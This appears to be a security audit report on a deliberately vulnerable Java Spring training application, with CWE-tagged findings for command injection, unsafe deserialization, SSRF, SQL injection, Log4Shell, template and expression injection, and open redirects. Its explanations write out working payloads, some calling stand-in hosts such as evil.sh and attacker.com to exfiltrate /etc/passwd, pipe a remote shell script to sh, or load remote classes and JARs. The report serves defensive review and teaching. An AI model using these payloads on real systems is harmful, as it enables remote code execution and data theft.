
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI registry exposed to remote deserialization attacks
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application creates an RMI registry on port 1099 bound to all network interfaces with no authentication, transport-level security, or deserialization filter. The RMI protocol natively relies on Java object deserialization: any client that can reach port 1099 can send arbitrary serialized objects to the registry and to the exported remote object, which the JVM deserializes without restriction (no JEP 290 deserialization filter is configured). An attacker who can reach the service can exploit deserialization gadget chains present on the server's classpath (e.g., Commons-Collections, CommonsBeanutils, etc.) to achieve remote code execution, or use the registry for remote class-loading style attacks. Impact is complete server compromise if any gadget library is present; at minimum, an unauthenticated remote service accepting attacker-controlled serialized data is exposed. Mitigations: restrict network exposure (bind to localhost/firewall), require client authentication, and configure a serialization filter (`-Djdk.serialFilter=...` / `ObjectInputFilter`) on the RMI registry and exported objects.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The user-supplied `filepath` request parameter is concatenated directly into a command string that is executed by `sh -c` via `ProcessBuilder`. Because the command is interpreted by a shell, an attacker can inject arbitrary shell metacharacters. As the Javadoc comment itself demonstrates, a request such as `GET /codeinject?filepath=/tmp;cat /etc/passwd` executes `sh -c "ls -la /tmp;cat /etc/passwd"`, running the attacker's command. This gives unauthenticated remote command execution on the server, and the command output is returned in the HTTP response, making exfiltration trivial. Any payload (`;`, `|`, `` ` ``, `$(...)`, `&&`, newlines) works.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated directly into a command executed by `sh -c`. An attacker sends a request to `/codeinject/host` with a header such as `Host: hacked by joychou;cat /etc/passwd` (or `Host: x; curl http://evil.sh/$(cat /etc/passwd | base64)`), causing arbitrary command execution on the server. This is exploitable by any client that can reach the endpoint, including through reverse proxies where the `Host` header is commonly forwarded verbatim. The command output is reflected back in the response body, enabling direct data exfiltration and full server compromise.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected arbitrary Origin with credentials enabled (CORS misconfiguration)
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint reflects the attacker-controlled `Origin` request header verbatim into the `Access-Control-Allow-Origin` response header while simultaneously setting `Access-Control-Allow-Credentials: true`. An attacker can host a page on any domain that issues a cross-origin `fetch`/`XMLHttpRequest` with `credentials: 'include'`; the browser will accept the response because the origin matches exactly, allowing the attacker's JavaScript to read responses that are authenticated with the victim's cookies/session. This breaks the same-origin policy for any victim visiting the attacker's site while logged into the application, permitting unauthorized reading of authenticated data (and, in combination with other endpoints, state-changing actions if the CSRF protection is bypassed via the same CORS trust). The whitelist-based variant at line 113 avoids this only because it validates the origin first; here no validation exists at all.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Deserialization of Attacker-Controlled Cookie (Java Native Deserialization RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The endpoint deserializes fully attacker-controlled data (the `rememberMe` cookie) using native Java serialization with no class filtering at all. Any gadget chain present on the application classpath (e.g., Commons-Collections `InvokerTransformer` chains, as noted in the file's own comment) can be supplied via a ysoserial-generated payload, base64-encoded into the cookie, resulting in unauthenticated remote code execution. The class comment itself documents the exploit: `java -jar ysoserial.jar CommonsCollections5 "open -a Calculator" | base64`.

### [CRITICAL] Jackson Polymorphic Deserialization via `enableDefaultTyping` (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-93`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` on an `ObjectMapper` deserializing a raw attacker-supplied `payload` parameter enables polymorphic type handling, allowing the attacker to specify arbitrary classes via `["classname", {...}]` JSON. Well-known gadget classes reachable from the classpath (e.g., `org.apache.xbean.propertyeditor.JndiConverter`, `com.sun.rowset.JdbcRowSetImpl`, `org.jsecurity.realm.jndi.JndiRealmFactory` — hinted in the commented-out line 87) can be instantiated with attacker-controlled properties, triggering JNDI lookup / remote class loading and thus unauthenticated RCE. This is the classic CVE-2017-7525 / Jackson-databind deserialization vulnerability class.

### [MEDIUM] Deserialization Filter Based on a Blacklist Is Bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-78`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "secured" endpoint still deserializes attacker-controlled cookie data, relying solely on a blacklist-based `ObjectInputStream` (`AntObjectInputStream`) to reject malicious classes. Blacklist approaches are inherently incomplete: any gadget chain whose classes are not on the list (new gadgets, application/library-specific classes, `javax.`/JDK gadget chains omitted from the list) bypasses the filter and achieves code execution. Deserializing untrusted input should be avoided entirely; if required, a strict allowlist of expected classes must be used. As implemented, this remains an exploitable deserialization sink, only narrowed by the blacklist's coverage.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Insecure Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    // 如果Content-Type不设置application/json格式，post数据会被url编码
    try {
        // 将post提交的string转换为json
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
    } catch (Exception e) {
        return e.toString();
    }
}
```
- **Explanation**: The controller passes attacker-controlled POST body directly to `JSON.parseObject()` without restricting autoType. In vulnerable fastjson versions (e.g., ≤ 1.2.24, and versions affected by the 1.2.47 bypass, depending on the dependency in the project), an attacker can supply a JSON payload with a `@type` key to instantiate arbitrary classes and trigger gadget chains, resulting in remote code execution. The class itself demonstrates this exact attack: the `main` method at line 33 contains a working TemplatesImpl-based gadget payload (`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` with a malicious `_bytecodes` stub that calls `Runtime.getRuntime().exec("open -a Calculator")`), confirming the application's fastjson dependency is exploitable. A remote unauthenticated attacker can POST a payload such as `{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["<malicious class>"],...}` (or the 1.2.47 `java.lang.Class` cache bypass payload) to `/fastjson/deserialize` to execute arbitrary commands on the server.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in unrestricted file upload via `getOriginalFilename()`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The uploaded file's name is taken verbatim from the multipart header (`getOriginalFilename()` is fully attacker-controlled) and concatenated to `/tmp/` without any sanitization or basename extraction. An attacker can supply a filename such as `../../../../etc/cron.d/pwn` or `../../webapps/ROOT/shell.jsp` to write arbitrary content to arbitrary filesystem locations writable by the application. Since `/file/upload` performs no validation of file type or content at all, this is an arbitrary file write that can lead to remote code execution (e.g., overwriting configuration files, cron jobs, or dropping a webshell into a served directory).

### [HIGH] Path traversal in picture upload bypassing all validation checks
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although this endpoint validates the file suffix, MIME type, and image content, the final write path is built from the attacker-controlled original filename, so traversal sequences (`../../`) are not neutralized. The validation checks are easily satisfied: the suffix check only inspects the text after the last `.` (e.g., `../../opt/app/conf/config.xml.jpg` passes the `.jpg` whitelist), the MIME type is client-supplied and can be set to `image/jpeg`, and the `isImage` check passes for any valid image — including a polyglot file (valid image bytes followed by appended payload data), since `ImageIO.read()` ignores trailing data. This lets an attacker overwrite or create files at arbitrary paths with attacker-controlled (polyglot) content, e.g., overwriting application configuration or writing script files whose content is partially attacker-controlled.

### [LOW] Race condition on static `randomFilePath` causes deletion of wrong files
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
private static String randomFilePath = "";
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a shared static field written in `convert()` and later passed to `deleteFile()`. With concurrent requests to `/file/upload/picture`, one thread can overwrite the path before another thread deletes it, causing the temporary file of one request to be deleted by another (or a legitimately uploaded file at a colliding path to be removed). This is an exploitable logic flaw under concurrency, though impact is limited to denial of the validation/cleanup mechanism rather than direct compromise.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Session cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT is stored in the `USER_COOKIE` cookie, but `cookie.setHttpOnly(true)` is never called. The cookie is therefore readable by client-side JavaScript, so any XSS vulnerability (stored, reflected, or in a same-origin dependency) allows an attacker to exfiltrate the JWT via `document.cookie` and replay it to impersonate the victim for up to 1 day. Since the token is a bearer credential and the cookie is set with `Path=/` (sent to every endpoint of the application), the exposure applies to the whole application. Setting `HttpOnly` mitigates theft via JavaScript.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — JNDI lookup RCE via user-controlled input passed to Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-74
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The HTTP request parameter `token` is passed directly into a Log4j 2 logger call. If a vulnerable Log4j 2 version (< 2.15.0, i.e., CVE-2021-44228 "Log4Shell") is on the classpath — which the code comment ("Fix: Update log4j to lastet version") confirms is the case — any string of the form `${jndi:ldap://attacker.com/x}` in `token` triggers a JNDI lookup. An attacker sends `GET /log4j?token=${jndi:ldap://attacker.com:1389/Exploit}` and the server connects back to the attacker-controlled LDAP/RMI endpoint, loading and executing attacker-supplied Java classes. This results in unauthenticated remote code execution on the server. Note the exploit requires the log level to be enabled (the comment notes default configs at error/fatal still trigger this since `logger.error` is used). Mitigation: upgrade Log4j to ≥ 2.17.1 (or 2.15+ minimum), or remove `log4j-core`, or set `log4j2.formatMsgNoLookups=true`.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in file read endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
with the sink:
```java
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `filepath` request parameter is passed directly, without any validation or sanitization, to `new File(imgFile)` / `Paths.get(imgFile)` and its contents are read and returned (Base64-encoded) in the HTTP response. An attacker can supply a relative traversal sequence such as `../../../../../etc/passwd` (as shown in the code's own comment) or an absolute path like `/etc/shadow` to read arbitrary files readable by the application process. Since the file content is returned to the attacker, this allows exfiltration of configuration files (e.g., `application.properties` with database credentials or secrets), private keys, and source code — leading to further compromise such as remote code execution if credentials are recovered.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress Expression Injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to `ExpressRunner.execute()` with no sandboxing, whitelist, or restriction of any kind. QLExpress is a full scripting/expression language that can invoke arbitrary Java classes and methods. Any unauthenticated attacker able to reach `/vuln1` achieves remote code execution by POSTing an expression such as the one referenced in the code's own comment:

```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Evil').newInstance();
```

or directly `Runtime.getRuntime().exec("...")`. This yields full command execution on the server, compromising confidentiality, integrity, and availability of the host. The result of the expression is even returned in the HTTP response (`r.toString()`), making the RCE trivially exploitable and output-readable. No authentication or authorization check is present on the endpoint.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation or sanitization. Any unauthenticated attacker can execute arbitrary operating system commands, e.g. `GET /rce/runtime/exec?cmd=id`, and the command output is returned in the HTTP response. This results in full server compromise.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: Although the command is split into an array, it is passed to `/bin/sh -c`, so shell metacharacters are interpreted. An attacker supplies arbitrary shell syntax via the `cmd` parameter (e.g. `?cmd=cat%20/etc/passwd` or `?cmd=whoami;curl%20attacker.com/shell.sh|sh`), achieving arbitrary command execution with the privileges of the application.

### [CRITICAL] Remote Code Execution via ScriptEngine loading attacker-controlled JavaScript URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a `load()` call evaluated by the Nashorn JS engine. Nashorn's `load()` can fetch and execute a remote script, and scripts have full Java access, so an attacker hosting a JS file (e.g. one calling `java.lang.Runtime.getRuntime().exec(...)`) gains arbitrary code execution via `GET /rce/jscmd?jsurl=http://attacker.com/evil.js`. Additionally, the `String.format` interpolation allows breaking out of the quoted string to inject arbitrary JS.

### [CRITICAL] Insecure Deserialization / RCE via unsafe SnakeYAML load
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows instantiating arbitrary Java classes from YAML tags. An attacker sends a payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker.com/yaml-payload.jar"]]]]` to `GET /rce/vuln/yarm?content=...`, causing the server to load a remote JAR and execute attacker code during deserialization.

### [CRITICAL] Arbitrary Code Execution via GroovyShell evaluating user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code with no sandboxing. Groovy provides direct access to Java APIs, so an attacker sends e.g. `GET /rce/groovy?content="id".execute()` to execute arbitrary commands or code on the server.

_Note_: The `/rce/sec/yarm` endpoint (lines 116–120) uses `SafeConstructor` and is not vulnerable.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:64-67`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query executed via `Statement` on `/sqli/jdbc/vuln`. An attacker can inject arbitrary SQL, e.g. `?username=' OR '1'='1` to dump all users (including password hashes returned in the response), or use `UNION SELECT` / stacked techniques to extract or modify data from any table. The query results (usernames and passwords) are returned directly in the HTTP response, making exploitation trivially verifiable.

### [CRITICAL] SQL Injection despite use of PreparedStatement (query built by concatenation)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-153`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: On `/sqli/jdbc/ps/vuln`, the user-controlled `username` is concatenated into the SQL string *before* it is passed to `prepareStatement`, so the prepared statement mechanism provides no protection. The payload `?username=joychou' or 'a'='a` bypasses the WHERE clause and returns all user records; arbitrary injection (UNION-based extraction, etc.) is possible with the results echoed back in the response.

### [HIGH] SQL Injection through MyBatis mapper (string substitution)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:181-184`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw `username` parameter is passed to `findByUserNameVuln01`, which (per the documented generated SQL `select * from users where username = 'joychou' or '1'='1'`) interpolates the value via MyBatis `${}` string substitution instead of `#{}` parameterization. An attacker can inject `' or '1'='1` or UNION payloads on `/sqli/mybatis/vuln01` to dump the entire `users` table, with results returned directly in the response.

### [HIGH] SQL Injection through MyBatis mapper in LIKE clause
- **File**: `src/main/java/org/joychou/controller/SQLI.java:191-194`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The `username` parameter is passed unsanitized to `findByUserNameVuln02`, whose generated SQL (`where username like '%joychou' or '1'='1%'`) shows the value is string-substituted into the query. The trailing `%` does not prevent injection — an attacker can break out of the query with a payload such as `?username=x%' or '1'='1` (or comment out the remainder with `--`) to return all rows or extract arbitrary data via UNION on `/sqli/mybatis/vuln02`.

### [HIGH] SQL Injection in ORDER BY clause via MyBatis mapper
- **File**: `src/main/java/org/joychou/controller/SQLI.java:201-204`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into the `ORDER BY` clause (documented generated SQL: `select * from users order by id desc-- asc`), where bind parameters cannot be used, so `${}` substitution is exploitable. An attacker can inject `?sort=id desc--` to alter ordering, and more importantly use boolean/error-based or time-based injection (e.g. `?sort=if(substring(user(),1,1)='r',1,sleep(5))`) to exfiltrate database contents, since ORDER BY positions cannot be UNION-ed but conditional expressions are accepted.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF with arbitrary file read via `URL.openStream()`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-130`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    int length;
    byte[] bytes = new byte[1024];
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
    while ((length = inputStream.read(bytes)) > 0) {
        outputStream.write(bytes, 0, length);
    }
```
- **Explanation**: The user-supplied `url` is passed directly to `new URL(url).openStream()` with no protocol or host validation. `URL.openStream()` supports non-HTTP schemes such as `file://`, `jar://`, `ftp://`, and `netdoc://`. An attacker requests `/ssrf/openStream?url=file:///etc/passwd` (as noted in the code's own comment) and the file contents are streamed back in the HTTP response, yielding arbitrary local file read. Internal network hosts are equally reachable (`http://169.254.169.254/latest/meta-data/` for cloud metadata theft).

### [HIGH] SSRF via `HttpURLConnection` with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The attacker-controlled `url` is fetched server-side with no scheme, host, or IP restriction, and redirects are followed by default. An attacker can probe and access internal services (e.g., Spring actuator endpoints, Redis via HTTP, cloud metadata at `169.254.169.254`), and the response body is returned to the attacker, enabling full read-based SSRF.

### [HIGH] SSRF via `HttpURLConnection` (`/ssrf/urlConnection/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: User-controlled `url` is fetched with no validation. `URLConnection` supports `file`, `ftp`, `jar`, `netdoc` schemes in addition to HTTP, and follows redirects by default, so an attacker can read local files (`file:///etc/passwd`) or pivot to internal services, with the response returned to the attacker.

### [HIGH] SSRF via Hutool `HttpUtil.get()`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The raw user-supplied `url` is fetched server-side with no security check. An attacker can force the server to issue arbitrary HTTP requests to internal-only hosts and read the responses, enabling internal service enumeration, cloud metadata theft, and interaction with unauthenticated internal APIs.

### [HIGH] SSRF via Apache HttpAsyncClient
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The user-controlled `url` is requested server-side with no validation and redirects followed by default. An attacker can access internal network resources and read the response body, enabling internal service exploitation and cloud instance metadata disclosure.

### [HIGH] SSRF via RestTemplate without any URL check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The user-supplied `url` is passed to `RestTemplate` with no scheme/host/IP validation and redirects followed by default. An attacker can make the server request arbitrary internal endpoints and receive the response, enabling SSRF-based attacks against internal infrastructure.

### [MEDIUM] SSRF DNS rebinding via TOCTOU between check and request
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-367
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The SSRF check resolves the hostname at validation time, then `HttpUtil.get(url)` performs a second, independent DNS resolution when the request is actually made. Because the JVM DNS cache is effectively disabled (the code itself sets `networkaddress.cache.negative.ttl` to `0`, and positive TTL can be similarly bypassed with a low-TTL DNS record), an attacker controlling a DNS server can return a benign public IP during the check and an internal IP (e.g., `169.254.169.254` or `127.0.0.1`) during the fetch, bypassing the blacklist and obtaining the response body.

### [MEDIUM] SSRF via RestTemplate despite redirect ban (no host validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277-282`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: Although redirects are banned, the user-supplied URL is never validated against a scheme or host/IP allowlist. An attacker can directly request internal addresses (e.g., `http://169.254.169.254/latest/meta-data/`, `http://127.0.0.1:8080/actuator/env`) and read the response body. Redirect protection only mitigates the redirect-based bypass, not direct internal access.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly and unvalidated into `Velocity.evaluate()`, which parses and executes it as a Velocity template. An attacker can inject arbitrary Velocity Template Language (VTL) directives via the `template` query parameter. Since Velocity templates can invoke arbitrary Java methods through reflection (e.g., `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")`), this allows unauthenticated remote code execution on the server. The impact is full system compromise, as demonstrated by the exploit payload in the code's own comment. The fix is to never pass user-controlled input as a template; instead, treat user input as data within the template context, or use a sandboxed template engine configuration.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection in `/spel/vuln1`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The attacker-controlled request parameter `value` is parsed and evaluated directly with `SpelExpressionParser` using the default `StandardEvaluationContext`, which grants full access to the Java type system. An attacker can send e.g. `?value=T(java.lang.Runtime).getRuntime().exec("calc")` to execute arbitrary operating-system commands, or use `T(java.lang.ProcessBuilder)` / `new java.io...` to read files, exfiltrate data, or achieve full remote code execution on the server.

### [CRITICAL] SpEL Template Injection in `/spel/vuln2`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: The attacker-controlled `value` is parsed as a SpEL template with `TemplateParserContext` and evaluated against a `StandardEvaluationContext`. Any payload wrapped in the template delimiters `#{...}` (e.g. `?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}`) is evaluated with full type access, allowing arbitrary command execution, file read/write, and complete server compromise. The explicit `StandardEvaluationContext` provides the same unrestricted type resolution as vuln1.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring `redirect:` prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly onto the Spring `redirect:` view prefix with no validation. A request such as `GET /urlRedirect/redirect?url=https://evil.example.com` makes Spring issue a `Location: https://evil.example.com` redirect. An attacker can abuse this in phishing campaigns, to steal OAuth/SSO tokens via redirect_uri flows, or to lend the trusted domain's credibility to malicious links. The codebase even ships a safe variant (`SecurityUtil.checkURL`) that is not used here.

### [HIGH] Open Redirect via attacker-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` request parameter is written verbatim into the HTTP `Location` header and a 301 status is set. Any attacker-supplied absolute URL (e.g. `/urlRedirect/setHeader?url=https://evil.example.com`) causes browsers to redirect to the attacker's site. Because the response is a permanent (301) redirect, browsers and crawlers may cache it, amplifying the phishing impact. No whitelist validation is performed.

### [HIGH] Open Redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
